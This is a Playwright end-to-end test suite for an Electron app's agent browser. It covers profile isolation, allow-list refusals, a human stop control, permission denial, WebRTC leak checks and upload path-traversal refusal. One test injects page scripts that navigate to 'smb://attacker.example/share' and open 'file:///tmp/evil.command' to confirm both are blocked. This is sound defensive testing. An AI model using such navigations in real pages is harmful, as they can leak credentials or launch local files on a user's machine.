import { _electron as electron, expect, test, type ElectronApplication } from '@playwright/test';
import { build } from 'esbuild';
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import http from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { createRequire } from 'node:module';

/**
 * #298 S6: the shared browser in a real Electron (the desktop's ElectronBrowser + the engine in-process, as in the
 * app). A chat's tab opens in a WebContentsView of its workspace's profile, through the allow-list proxy; a restart
 * brings the same address back; agent A's profile holds no cookie of agent B; a host outside the allow-list is
 * refused in the pane; Master's input always reaches the page and, during the agent's live run, counts as Stop (#525).
 * The pane UI (#306) is not part of S6.
 */

const root = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
const out = join(root, 'e2e', 'electron', '.out');
const electronBin = createRequire(join(root, 'package.json'))('electron') as unknown as string;

test.describe.configure({ mode: 'serial' });

test.beforeAll(async () => {
  await build({
    entryPoints: [join(root, 'e2e', 'electron', 'browser-app.ts')],
    bundle: true,
    platform: 'node',
    format: 'esm',
    target: 'node22',
    outfile: join(out, 'browser-app.mjs'),
    external: ['electron', 'better-sqlite3', 'sharp', 'sherpa-onnx-node', 'bufferutil', 'utf-8-validate'],
    banner: { js: "import { createRequire as __cr } from 'node:module'; const require = __cr(import.meta.url);" },
    logLevel: 'warning',
  });
  cpSync(join(root, 'packages', 'engine', 'src', 'store', 'migrations'), join(out, 'migrations'), { recursive: true });
});

/** A local site: sets a cookie, counts clicks on its button. Loopback goes direct (the agent's dev server). */
async function site(): Promise<{ url: string; close(): Promise<void> }> {
  const s = http.createServer((req, res) => {
    if (req.url?.startsWith('/quote')) {
      res.setHeader('content-type', 'text/html');
      return res.end(
        `<title>Quote</title><body style="margin:0;font:20px sans-serif"><p id=t style="position:fixed;left:10px;top:10px;margin:0">Plans start at nine euros</p><input id=i style="position:fixed;left:10px;top:100px;width:300px"><div id=ce contenteditable style="position:fixed;left:10px;top:160px;width:300px;height:30px;border:1px solid">edit</div><p id=n style="position:fixed;left:10px;top:220px;margin:0;user-select:none">Not selectable</p></body>`,
      );
    }
    if (req.url?.startsWith('/upload')) {
      // #511: X's shape, a hidden file input next to an « Add photos » button; the page shows what it got.
      res.setHeader('content-type', 'text/html');
      return res.end(
        `<title>Upload</title><div><button id=add aria-label="Add photos" style="width:120px;height:40px">+</button><input type=file id=f accept="image/*,video/*" style="display:none" onchange="document.getElementById('got').textContent='got '+this.files[0].name+' '+this.files[0].size"></div><p id=got>nothing</p>`,
      );
    }
    if (req.url?.startsWith('/dialogs')) {
      // #520: buttons that open each dialog, and a draft that asks to stay (beforeunload, X's composer).
      res.setHeader('content-type', 'text/html');
      return res.end(
        `<title>Dialogs</title><button id=a onclick="alert('Saved!');document.getElementById('r').textContent='alerted'">Alert</button><button id=c onclick="document.getElementById('r').textContent='confirm '+confirm('Delete this post?')">Confirm</button><button id=p onclick="document.getElementById('r').textContent='prompt '+prompt('Your name?','anon')">Prompt</button><textarea id=draft aria-label="Draft" oninput="window.onbeforeunload=(e)=>{e.preventDefault();e.returnValue=''}"></textarea><p id=r>none</p>`,
      );
    }
    if (req.url?.startsWith('/dl')) res.setHeader('content-disposition', 'attachment; filename="atlas.dmg"');
    res.setHeader('set-cookie', `visit=${encodeURIComponent(req.url ?? '/')}; Path=/; Max-Age=3600`);
    res.setHeader('content-type', 'text/html');
    res.end(
      `<title>Site ${req.url}</title><button id=b style="position:fixed;left:0;top:0;width:400px;height:300px" onclick="this.dataset.n=(+this.dataset.n||0)+1;this.textContent=this.dataset.n" data-n=0>0</button><input id=i style="position:fixed;top:320px">`,
    );
  });
  await new Promise<void>((ok) => s.listen(0, '127.0.0.1', () => ok()));
  return { url: `http://127.0.0.1:${(s.address() as { port: number }).port}`, close: () => new Promise((ok) => s.close(() => ok())) };
}

async function launch(dataDir: string) {
  const app = await electron.launch({ executablePath: electronBin, args: [join(out, 'browser-app.mjs')], env: { ...process.env, ATLAS_E2E_DIR: dataDir } as Record<string, string> });
  await expect.poll(() => app.evaluate(() => !!(globalThis as { __atlas?: unknown }).__atlas), { timeout: 30_000 }).toBe(true);
  const url = await app.evaluate(() => (globalThis as unknown as { __atlas: { url: string } }).__atlas.url);
  const call = async <T = unknown>(method: string, path: string, body?: unknown): Promise<{ status: number; body: T }> => {
    const r = await fetch(url + '/api' + path, { method, headers: { 'content-type': 'application/json' }, body: body === undefined ? undefined : JSON.stringify(body) });
    const t = await r.text();
    return { status: r.status, body: (t ? JSON.parse(t) : null) as T };
  };
  /** What a tab's view shows (address, page text), read in the Electron main process. */
  const view = (chatId: string) =>
    app.evaluate(async (_e, id) => {
      const tab = (globalThis as any).__atlas.host.tabs.get(id);
      if (!tab) return null;
      const wc = tab.view.webContents;
      const b = tab.view.getBounds();
      // onScreen: laid over the window (#539: a tab off screen is laid outside it, sized, drawn while the agent drives)
      return { url: wc.getURL() as string, visible: tab.view.getVisible() as boolean, onScreen: (tab.view.getVisible() as boolean) && b.x >= 0, size: [b.width, b.height] as number[], text: wc.isLoading() ? null : ((await wc.executeJavaScript('document.body?.innerText ?? ""')) as string) };
    }, chatId);
  return { app, call, view };
}

type Tab = { chatId: string; url: string | null; title: string; loading: boolean; error: string | null; running: boolean; stopped: boolean };

let dataDir: string;
let atlas: Awaited<ReturnType<typeof launch>>;
let web: Awaited<ReturnType<typeof site>>;
let app: ElectronApplication;

test.beforeEach(async () => {
  dataDir = mkdtempSync(join(tmpdir(), 'atlas-e2e-browser-'));
  web = await site();
  atlas = await launch(dataDir);
  app = atlas.app;
});

test.afterEach(async () => {
  await app.close().catch(() => {});
  await web.close();
  rmSync(dataDir, { recursive: true, force: true });
});

test('a chat’s link opens in its view, shown in the pane’s place; a restart brings the same address back', async () => {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  const opened = await atlas.call<Tab>('POST', `/browser/tabs/${chat.id}/open`, { url: web.url + '/first' });
  expect(opened.status).toBe(200);
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 600, height: 700 } });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body).toMatchObject({ url: web.url + '/first', title: 'Site /first', loading: false, error: null });
  expect(await atlas.view(chat.id)).toMatchObject({ url: web.url + '/first', visible: true });
  // A link followed inside the page: the new address is stored.
  await app.evaluate((_e, [id, to]) => (globalThis as any).__atlas.host.tabs.get(id).view.webContents.loadURL(to), [chat.id, web.url + '/second'] as const);
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body.url).toBe(web.url + '/second');

  await app.close();
  atlas = await launch(dataDir);
  app = atlas.app;
  expect((await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body).toMatchObject({ url: web.url + '/second' });
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 600, height: 700 } });
  await expect.poll(async () => (await atlas.view(chat.id))?.url).toBe(web.url + '/second');
});

test('one profile per workspace: agent A’s partition holds no cookie of agent B', async () => {
  const models = (await atlas.call<{ id: string }[]>('GET', '/models')).body;
  expect((await atlas.call('POST', '/agents', { id: 'bob', modelId: models[0]!.id })).status).toBe(201);
  const a = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  const b = (await atlas.call<{ id: string }>('POST', '/agents/bob/chats')).body;
  await atlas.call('POST', `/browser/tabs/${a.id}/open`, { url: web.url + '/from-a' });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${a.id}`)).body.loading).toBe(false);
  const pid = (await atlas.call<{ id: string }[]>('GET', '/projects')).body[0]!.id;
  const cookies = (partition: string) => app.evaluate(async ({ session }, p) => (await session.fromPartition(p).cookies.get({})).map((c) => `${c.name}=${c.value}`), partition);
  expect(await cookies(`persist:ws-${pid}-atlas`)).toEqual(['visit=%2Ffrom-a']);
  expect(await cookies(`persist:ws-${pid}-bob`)).toEqual([]);
  await atlas.call('POST', `/browser/tabs/${b.id}/open`, { url: web.url + '/from-b' });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${b.id}`)).body.loading).toBe(false);
  expect(await cookies(`persist:ws-${pid}-bob`)).toEqual(['visit=%2Ffrom-b']);
  expect(await cookies(`persist:ws-${pid}-atlas`)).toEqual(['visit=%2Ffrom-a']);
  expect(await cookies('persist:master')).toEqual([]);
});

test('a host outside the workspace’s allow-list is refused in the pane, with the reason', async () => {
  const pid = (await atlas.call<{ id: string }[]>('GET', '/projects')).body[0]!.id;
  await atlas.call('PATCH', `/projects/${pid}`, { network: 'hosts', allowedHosts: ['github.com'] });
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  await atlas.call('POST', `/browser/tabs/${chat.id}/open`, { url: 'https://example.com/' });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body.error, { timeout: 20_000 }).toBe(
    "example.com is not in this workspace's allowed hosts (Settings → Workspaces)",
  );
  const refusals = (await atlas.call<{ host: string }[]>('GET', `/projects/${pid}/refusals`)).body;
  expect(refusals.map((r) => r.host)).toContain('example.com');
  // The agent's dev server (loopback) still opens.
  await atlas.call('POST', `/browser/tabs/${chat.id}/open`, { url: web.url + '/dev' });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body).toMatchObject({ title: 'Site /dev', error: null });
});

test('#525: Master’s input always reaches the page; during the agent’s live run it counts as Stop; the agent’s CDP input is not Master’s', async () => {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  await atlas.call('POST', `/browser/tabs/${chat.id}/open`, { url: web.url + '/input' });
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 600, height: 700 } });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body.loading).toBe(false);
  /** Master's click: a real mouse press and release in the view (what the window would deliver). */
  const masterClick = () =>
    app.evaluate(async (_e, id) => {
      const wc = (globalThis as any).__atlas.host.tabs.get(id).view.webContents;
      wc.sendInputEvent({ type: 'mouseDown', x: 100, y: 100, button: 'left', clickCount: 1 });
      wc.sendInputEvent({ type: 'mouseUp', x: 100, y: 100, button: 'left', clickCount: 1 });
      await new Promise((ok) => setTimeout(ok, 300));
    }, chat.id);
  const count = async () => (await atlas.view(chat.id))?.text?.match(/^\d+/)?.[0];
  const tab = async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body;
  const agentClick = () =>
    app.evaluate(async (_e, id) => {
      const b = (globalThis as any).__atlas.engine.browser;
      for (const type of ['mousePressed', 'mouseReleased']) await b.cdp(id, 'Input.dispatchMouseEvent', { type, x: 100, y: 100, button: 'left', clickCount: 1 }, 'agent');
      b.acted(id, { verb: 'clicked', target: 'Count', point: { x: 100, y: 100 } });
    }, chat.id);
  /** A run of the chat's agent going now (what Stop stops). */
  const liveRun = (runId: string) =>
    app.evaluate(
      (_e, [id, r]) =>
        void (globalThis as any).__atlas.engine.db
          .prepare("INSERT INTO runs (id, card_id, agent_id, status, started_at) VALUES (?, ?, 'atlas', 'running', ?)")
          .run(r, id, new Date().toISOString()),
      [chat.id, runId] as const,
    );

  // No live run: Master's click reaches the page, nothing is stopped.
  await masterClick();
  await expect.poll(count).toBe('1');
  expect(await tab()).toMatchObject({ running: false, stopped: false });

  // The agent's run is live and acting: its CDP click is not Master's input (no Stop).
  await liveRun('r_e2e');
  await agentClick();
  await expect.poll(count).toBe('2');
  await expect.poll(() => app.evaluate((_e, id) => (globalThis as any).__atlas.host.tabs.get(id).agentInput, chat.id)).toBe(0);
  expect(await tab()).toMatchObject({ running: true, stopped: false });
  // Master's click: it reaches the page, and stops the agent's browser for this run.
  await masterClick();
  await expect.poll(count).toBe('3');
  await expect.poll(async () => (await tab()).stopped).toBe(true);
  const stopped = await app.evaluate((_e, id) => (globalThis as any).__atlas.engine.browser.stoppedFor(id, 'r_e2e'), chat.id);
  expect(stopped).toBe(true);
  // Master keeps using it.
  await masterClick();
  await expect.poll(count).toBe('4');
});

test('#520: alert, confirm, prompt on an agent tab never hang its calls; the snapshot shows each, dialog answers it; browser_open leaves a page that asks to stay', async () => {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  const tool = (name: string, input: unknown) =>
    app.evaluate((_e, [n, i, id]) => (globalThis as any).__atlas.tool(n, i, id), [name, input, chat.id] as const) as Promise<{ output: string; isError: boolean }>;
  const ref = (snap: string, name: string) => Number(snap.match(new RegExp(`- button "${name}" \\[ref=(\\d+)\\]`))?.[1]);
  const result = () => app.evaluate((_e, id) => (globalThis as any).__atlas.host.tabs.get(id).view.webContents.executeJavaScript('document.getElementById("r").textContent'), chat.id);
  await app.evaluate(() => void ((globalThis as any).__atlas.engine.browser.callMs = 10_000));

  const snap = (await tool('browser_open', { url: web.url + '/dialogs' })).output;
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 600, height: 700 } });
  for (const [button, kind, message, answer, text, after] of [
    ['Alert', 'alert', 'Saved!', 'accept', undefined, 'alerted'],
    ['Confirm', 'confirm', 'Delete this post?', 'dismiss', undefined, 'confirm false'],
    ['Confirm', 'confirm', 'Delete this post?', 'accept', undefined, 'confirm true'],
    ['Prompt', 'prompt', 'Your name?', 'accept', 'munih', 'prompt munih'],
  ] as const) {
    const t0 = Date.now();
    const clicked = await tool('browser_act', { action: 'click', ref: ref(snap, button) });
    expect(Date.now() - t0).toBeLessThan(8_000); // the bound is 10 s: it came back on the dialog, not the timeout
    expect(clicked.isError).toBe(false);
    expect(clicked.output).toContain(`Dialog (${kind}: « ${message} »)`);
    // Left open, it freezes nothing: a snapshot comes back at once with it.
    const t1 = Date.now();
    expect((await tool('browser_snapshot', {})).output).toContain(`Dialog (${kind}:`);
    expect(Date.now() - t1).toBeLessThan(3_000);
    const answered = await tool('browser_act', { action: 'dialog', answer, ...(text ? { text } : {}) });
    expect(answered.isError).toBe(false);
    expect(answered.output).not.toContain('Dialog (');
    await expect.poll(result).toBe(after);
  }

  // beforeunload: a draft typed (the agent's input is a user gesture), then the agent leaves: left anyway, said so.
  const fresh = (await tool('browser_snapshot', {})).output;
  const draft = Number(fresh.match(/- textbox "Draft" \[ref=(\d+)\]/)?.[1]);
  expect((await tool('browser_act', { action: 'type', ref: draft, text: 'a draft' })).isError).toBe(false);
  const left = await tool('browser_open', { url: web.url + '/after' });
  expect(left.isError).toBe(false);
  expect(left.output).toMatch(/^The page asked to stay \(beforeunload\): left anyway, its unsaved input discarded\.\nPage: Site \/after/);

  // A dialog the page opens by itself, while no call waits: the next snapshot shows it; browser_open dismisses it.
  await tool('browser_open', { url: web.url + '/dialogs' });
  void app.evaluate((_e, id) => (globalThis as any).__atlas.host.tabs.get(id).view.webContents.executeJavaScript('setTimeout(() => alert("By itself"), 0); 1'), chat.id);
  await expect.poll(async () => (await tool('browser_snapshot', {})).output).toContain('Dialog (alert: « By itself »)');
  const away = await tool('browser_open', { url: web.url + '/away' });
  expect(away.output).toMatch(/^The page had a dialog open \(alert: « By itself »\): dismissed to leave it\.\nPage: Site \/away/);
  await app.evaluate(() => void ((globalThis as any).__atlas.engine.browser.callMs = 60_000));
});

/** A tab of agent atlas on the local site, on screen, loaded. */
async function agentTab(path: string): Promise<string> {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  await atlas.call('POST', `/browser/tabs/${chat.id}/open`, { url: web.url + path });
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 600, height: 700 } });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body).toMatchObject({ loading: false, error: null });
  return chat.id;
}
/** Runs `code` in the tab's page (no user gesture: what a page does by itself). */
const inPage = (id: string, code: string) =>
  app.evaluate((_e, [tid, c]) => (globalThis as any).__atlas.host.tabs.get(tid).view.webContents.executeJavaScript(c), [id, code] as const);
const opened = () => app.evaluate(() => [...(globalThis as any).__atlas.opened] as string[]);
const tabError = async (id: string) => (await atlas.call<Tab>('GET', `/browser/tabs/${id}`)).body.error;

test('a page cannot hand smb:, file: or app schemes to the system; mailto: and downloads leave only after Master’s click', async () => {
  const id = await agentTab('/schemes');
  // By itself, a page gets nothing out: not smb: (mount a share), not file:, not a custom app scheme, not even mailto:.
  for (const code of [`location.href = 'smb://attacker.example/share'`, `window.open('file:///tmp/evil.command')`, `location.href = 'zoommtg://x'`]) {
    await inPage(id, code);
    await expect.poll(() => tabError(id)).toMatch(/outside Atlas: refused \(only mailto: and tel: links/);
  }
  await inPage(id, `location.href = 'mailto:a@b.test'`);
  await expect.poll(() => tabError(id)).toContain('without your click');
  await inPage(id, `location.href = '${web.url}/dl'`);
  await expect.poll(() => tabError(id)).toMatch(/\/dl outside Atlas without your click/);
  expect(await opened()).toEqual([]);

  // Master's own click: the mailto: link, then the download, go to the system (each click once).
  const clickTo = async (target: string) => {
    await inPage(id, `document.getElementById('b').onclick = () => { location.href = ${JSON.stringify(target)} }; 0`);
    await app.evaluate(async (_e, tid) => {
      const wc = (globalThis as any).__atlas.host.tabs.get(tid).view.webContents;
      wc.sendInputEvent({ type: 'mouseDown', x: 100, y: 100, button: 'left', clickCount: 1 });
      wc.sendInputEvent({ type: 'mouseUp', x: 100, y: 100, button: 'left', clickCount: 1 });
    }, id);
  };
  await clickTo('mailto:a@b.test');
  await expect.poll(opened).toEqual(['mailto:a@b.test']);
  await clickTo(web.url + '/dl');
  await expect.poll(opened).toEqual(['mailto:a@b.test', web.url + '/dl']);
  // Master's click does not open smb: either.
  await clickTo('smb://attacker.example/share');
  await expect.poll(() => tabError(id)).toContain('smb://attacker.example/share outside Atlas: refused');
  expect(await opened()).toHaveLength(2);
});

test('every permission is denied: microphone, camera, notifications, location (agent tabs and Master’s pane)', async () => {
  const id = await agentTab('/perm');
  await atlas.call('POST', `/browser/tabs/master/open`, { url: web.url + '/perm-master' });
  await atlas.call('PUT', '/browser/view', { chatId: 'master', bounds: { x: 600, y: 80, width: 600, height: 700 } });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/master`)).body).toMatchObject({ loading: false, error: null });
  const probe = `(async () => {
    const t = (p) => Promise.race([p, new Promise((r) => setTimeout(() => r('timeout'), 3000))]);
    const media = await t(navigator.mediaDevices.getUserMedia({ audio: true }).then(() => 'granted', (e) => 'denied:' + e.name));
    const camera = await t(navigator.mediaDevices.getUserMedia({ video: true }).then(() => 'granted', (e) => 'denied:' + e.name));
    const notif = await t(Notification.requestPermission());
    const geo = await t(new Promise((r) => navigator.geolocation.getCurrentPosition(() => r('granted'), (e) => r('denied:' + e.code))));
    const mic = (await navigator.permissions.query({ name: 'microphone' })).state;
    return { media, camera, notif, geo, mic };
  })()`;
  for (const tab of [id, 'master']) {
    const r = await inPage(tab, probe);
    expect(r.media).toMatch(/^denied/);
    expect(r.camera).toMatch(/^denied/);
    expect(r.notif).toBe('denied');
    expect(r.geo).toMatch(/^denied/);
    expect(r.mic).toBe('denied');
  }
});

test('WebRTC sends no UDP past the proxy: no host or srflx UDP candidate on Allowed hosts or Off', async () => {
  const pid = (await atlas.call<{ id: string }[]>('GET', '/projects')).body[0]!.id;
  const gather = `(async () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
    pc.createDataChannel('x');
    const seen = [];
    pc.onicecandidate = (e) => e.candidate && seen.push(e.candidate.candidate);
    await pc.setLocalDescription(await pc.createOffer());
    await new Promise((r) => { pc.onicegatheringstatechange = () => pc.iceGatheringState === 'complete' && r(); setTimeout(r, 4000); });
    pc.close();
    return seen;
  })()`;
  for (const level of ['hosts', 'off'] as const) {
    await atlas.call('PATCH', `/projects/${pid}`, { network: level, allowedHosts: ['github.com'] });
    const id = await agentTab('/rtc-' + level);
    const candidates = (await inPage(id, gather)) as string[];
    expect(candidates.filter((c) => / udp /i.test(c))).toEqual([]);
  }
});

test('agent tools (S7): snapshot → click → type → Master stops it (#525) → refused for the run → a new run sees Master’s edit', async () => {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  const tool = (name: string, input: unknown, runId = 'r_e2e') =>
    app.evaluate((_e, [n, i, id, r]) => (globalThis as any).__atlas.tool(n, i, id, r), [name, input, chat.id, runId] as const) as Promise<{ output: string; isError: boolean }>;
  const liveRun = (runId: string) =>
    app.evaluate(
      (_e, [id, r]) => {
        const db = (globalThis as any).__atlas.engine.db;
        db.prepare("UPDATE runs SET status = 'done' WHERE card_id = ?").run(id);
        db.prepare("INSERT INTO runs (id, card_id, agent_id, status, started_at) VALUES (?, ?, 'atlas', 'running', ?)").run(r, id, new Date().toISOString());
      },
      [chat.id, runId] as const,
    );
  await liveRun('r_e2e');
  const ref = (snap: string, role: string) => Number(snap.match(new RegExp(`- ${role}[^\\n]*\\[ref=(\\d+)\\]`))?.[1]);

  const opened = await tool('browser_open', { url: web.url + '/tools' });
  expect(opened.isError).toBe(false);
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 600, height: 700 } });
  const snap = await tool('browser_snapshot', {});
  expect(snap.output).toContain(`Page: Site /tools\nURL: ${web.url}/tools`);
  const button = ref(snap.output, 'button');
  const box = ref(snap.output, 'textbox');
  expect(button).toBeGreaterThan(0);
  expect(box).toBeGreaterThan(0);

  const clicked = await tool('browser_act', { action: 'click', ref: button });
  expect(clicked.isError).toBe(false);
  expect(clicked.output).toMatch(/- button "1" \[ref=\d+\]/);
  const typed = await tool('browser_act', { action: 'type', ref: box, text: 'munih' });
  expect(typed.output).toMatch(/- textbox \[ref=\d+\] value="munih" focused/);

  // Master's Stop: the agent's calls are refused for the rest of the run; Master types in the box (real key events).
  expect((await atlas.call<Tab>('POST', `/browser/tabs/${chat.id}/stop`)).body).toMatchObject({ running: true, stopped: true });
  expect(await tool('browser_act', { action: 'click', ref: button })).toEqual({ output: expect.stringMatching(/^Master stopped your browser work/), isError: true });
  await app.evaluate(async (_e, id) => {
    const wc = (globalThis as any).__atlas.host.tabs.get(id).view.webContents;
    for (const c of ' and Master') wc.sendInputEvent({ type: 'char', keyCode: c });
    await new Promise((ok) => setTimeout(ok, 300));
  }, chat.id);
  await expect.poll(async () => app.evaluate((_e, id) => (globalThis as any).__atlas.host.tabs.get(id).view.webContents.executeJavaScript('document.getElementById("i").value'), chat.id)).toBe('munih and Master');

  // A new run browses again and reads the page as Master left it.
  await liveRun('r_e2e_2');
  const back = await tool('browser_snapshot', {}, 'r_e2e_2');
  expect(back.isError).toBe(false);
  expect(back.output.startsWith('Page: Site /tools')).toBe(true);
  expect(back.output).toContain('value="munih and Master"');
});

test('#539: in a tab not on screen (never shown, then hidden), the agent’s click presses the button and its screenshot is a real png', async () => {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  const tool = (name: string, input: unknown) =>
    app.evaluate((_e, [n, i, id]) => (globalThis as any).__atlas.tool(n, i, id), [name, input, chat.id] as const) as Promise<{ output: string; isError: boolean; images?: unknown[] }>;
  const clicks = () => app.evaluate((_e, id) => (globalThis as any).__atlas.host.tabs.get(id).view.webContents.executeJavaScript('document.getElementById("b").dataset.n'), chat.id);
  const shot = async () => {
    const r = await tool('browser_snapshot', { image: true });
    expect(r.isError, r.output).toBe(false);
    const file = r.output.match(/Screenshot saved: (\S+)/)?.[1];
    const bytes = readFileSync(join(dataDir, 'workspaces', 'atlas', file!));
    expect(bytes.subarray(1, 4).toString()).toBe('PNG');
    expect(bytes.length).toBeGreaterThan(1000);
  };

  const snap = await tool('browser_open', { url: web.url + '/hidden' });
  expect(await atlas.view(chat.id)).toMatchObject({ onScreen: false, size: [1280, 800] });
  const button = Number(snap.output.match(/- button "0" \[ref=(\d+)\]/)?.[1]);
  expect(button).toBeGreaterThan(0);
  expect((await tool('browser_act', { action: 'click', ref: button })).isError).toBe(false);
  await expect.poll(clicks).toBe('1');
  await shot();

  // Shown in the pane, then the pane goes elsewhere: the tab, hidden again, still takes clicks and draws.
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 500, height: 600 } });
  expect(await atlas.view(chat.id)).toMatchObject({ onScreen: true, size: [500, 600] });
  expect((await tool('browser_act', { action: 'click', ref: button })).isError).toBe(false);
  await expect.poll(clicks).toBe('2');
  await shot();
  await atlas.call('PUT', '/browser/view', { chatId: null });
  expect(await atlas.view(chat.id)).toMatchObject({ onScreen: false, size: [500, 600] });
  expect((await tool('browser_act', { action: 'click', ref: button })).isError).toBe(false);
  await expect.poll(clicks).toBe('3');
  await shot();
});

test('#511: upload puts a workspace file in the hidden file input next to the button; the page reads it', async () => {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  const tool = (name: string, input: unknown) =>
    app.evaluate((_e, [n, i, id]) => (globalThis as any).__atlas.tool(n, i, id), [name, input, chat.id] as const) as Promise<{ output: string; isError: boolean }>;
  const workdir = join(dataDir, 'workspaces', 'atlas');
  mkdirSync(join(workdir, 'media'), { recursive: true });
  writeFileSync(join(workdir, 'media', 'shot.png'), Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64'));
  const snap = await tool('browser_open', { url: web.url + '/upload' });
  const button = Number(snap.output.match(/- button "Add photos" \[ref=(\d+)\]/)?.[1]);
  expect(button).toBeGreaterThan(0);
  const r = await tool('browser_act', { action: 'upload', ref: button, path: 'media/shot.png' });
  expect(r.isError).toBe(false);
  expect(r.output).toContain('Attached media/shot.png (70 bytes) to the file input.');
  expect(r.output).toContain('got shot.png 70');
  expect((await tool('browser_act', { action: 'upload', ref: button, path: '../x.png' })).output).toMatch(/^upload refused/);
});

test('#368: Master’s selection on the page is read in Atlas’s world and drawn as Atlas’s pill; Q quotes it; Q in an input or a contenteditable is the page’s', async () => {
  const chat = (await atlas.call<{ id: string }>('POST', '/agents/atlas/chats')).body;
  await atlas.call('POST', `/browser/tabs/${chat.id}/open`, { url: web.url + '/quote' });
  await atlas.call('PUT', '/browser/view', { chatId: chat.id, bounds: { x: 600, y: 80, width: 600, height: 700 } });
  await expect.poll(async () => (await atlas.call<Tab>('GET', `/browser/tabs/${chat.id}`)).body).toMatchObject({ title: 'Quote', loading: false });
  const input = (events: Record<string, unknown>[]) =>
    app.evaluate(async (_e, [id, evs]) => {
      const wc = (globalThis as any).__atlas.host.tabs.get(id).view.webContents;
      for (const ev of evs) wc.sendInputEvent(ev);
      await new Promise((ok) => setTimeout(ok, 300));
    }, [chat.id, events] as const);
  const dbl = (x: number, y: number) =>
    input([
      { type: 'mouseDown', x, y, button: 'left', clickCount: 1 },
      { type: 'mouseUp', x, y, button: 'left', clickCount: 1 },
      { type: 'mouseDown', x, y, button: 'left', clickCount: 2 },
      { type: 'mouseUp', x, y, button: 'left', clickCount: 2 },
    ]);
  const click = (x: number, y: number) => input([{ type: 'mouseDown', x, y, button: 'left', clickCount: 1 }, { type: 'mouseUp', x, y, button: 'left', clickCount: 1 }]);
  const key = (k: string) => input([{ type: 'keyDown', keyCode: k }, { type: 'char', keyCode: k }, { type: 'keyUp', keyCode: k }]);
  const sels = () => app.evaluate(() => (globalThis as any).__atlas.events.filter((e: any) => e.type === 'browser.selection') as { sel: { text: string; selector: string; rect: { x: number } } | null; quote?: string }[]);
  const page = (code: string) => app.evaluate((_e, [id, c]) => (globalThis as any).__atlas.host.tabs.get(id).view.webContents.executeJavaScript(c), [chat.id, code] as const);

  // A double click on « nine »: the selection is said, with where it sits; the page's own world sees no Atlas global.
  await dbl(160, 22);
  await expect.poll(async () => (await sels()).at(-1)?.sel?.text).toBe('nine');
  expect((await sels()).at(-1)!.sel!.selector).toContain('#t');
  expect(await page('Object.keys(window).filter((k) => /atlas/i.test(k)).length')).toBe(0);
  // The pill: Atlas's own view, over the page (the site's DOM is untouched).
  await atlas.call('PUT', `/browser/tabs/${chat.id}/pill`, { pill: { x: 700, y: 60, colors: { bg: '#222', border: '#444', text: '#eee', accent: '#7af', chip: '#333', faint: '#999' }, sans: 'sans-serif', mono: 'monospace' } });
  await expect.poll(() => app.evaluate(() => (globalThis as any).__atlas.host.pillView?.getVisible() ?? false)).toBe(true);
  expect(await page('!!document.querySelector(".qt-pop")')).toBe(false);
  // Q quotes it (the key never reaches the page).
  await page('window.__keys = 0; addEventListener("keydown", () => window.__keys++, true); 0');
  await key('q');
  await expect.poll(async () => (await sels()).at(-1)?.quote).toBe('key');
  expect(await page('window.__keys')).toBe(0);
  // The wheel scrolls the page from under it: the selection and the pill go.
  await input([{ type: 'mouseWheel', x: 100, y: 100, deltaX: 0, deltaY: -50 }]);
  await expect.poll(async () => (await sels()).at(-1)?.sel ?? null).toBeNull();

  // Q in an input: a q typed, nothing quoted.
  const quotes = async () => (await sels()).filter((e) => e.quote).length;
  const before = await quotes();
  await dbl(160, 22);
  await click(100, 110);
  await key('q');
  await expect.poll(() => page('document.getElementById("i").value')).toBe('q');
  // And in a contenteditable.
  await dbl(160, 22);
  await click(200, 175);
  await key('q');
  await expect.poll(() => page('document.getElementById("ce").textContent')).toContain('q');
  expect(await quotes()).toBe(before);
  // A selection the page forbids (user-select: none): nothing said.
  await click(400, 400);
  await expect.poll(async () => (await sels()).at(-1)?.sel ?? null).toBeNull();
  await dbl(40, 230);
  await new Promise((ok) => setTimeout(ok, 300));
  expect((await sels()).at(-1)?.sel ?? null).toBeNull();
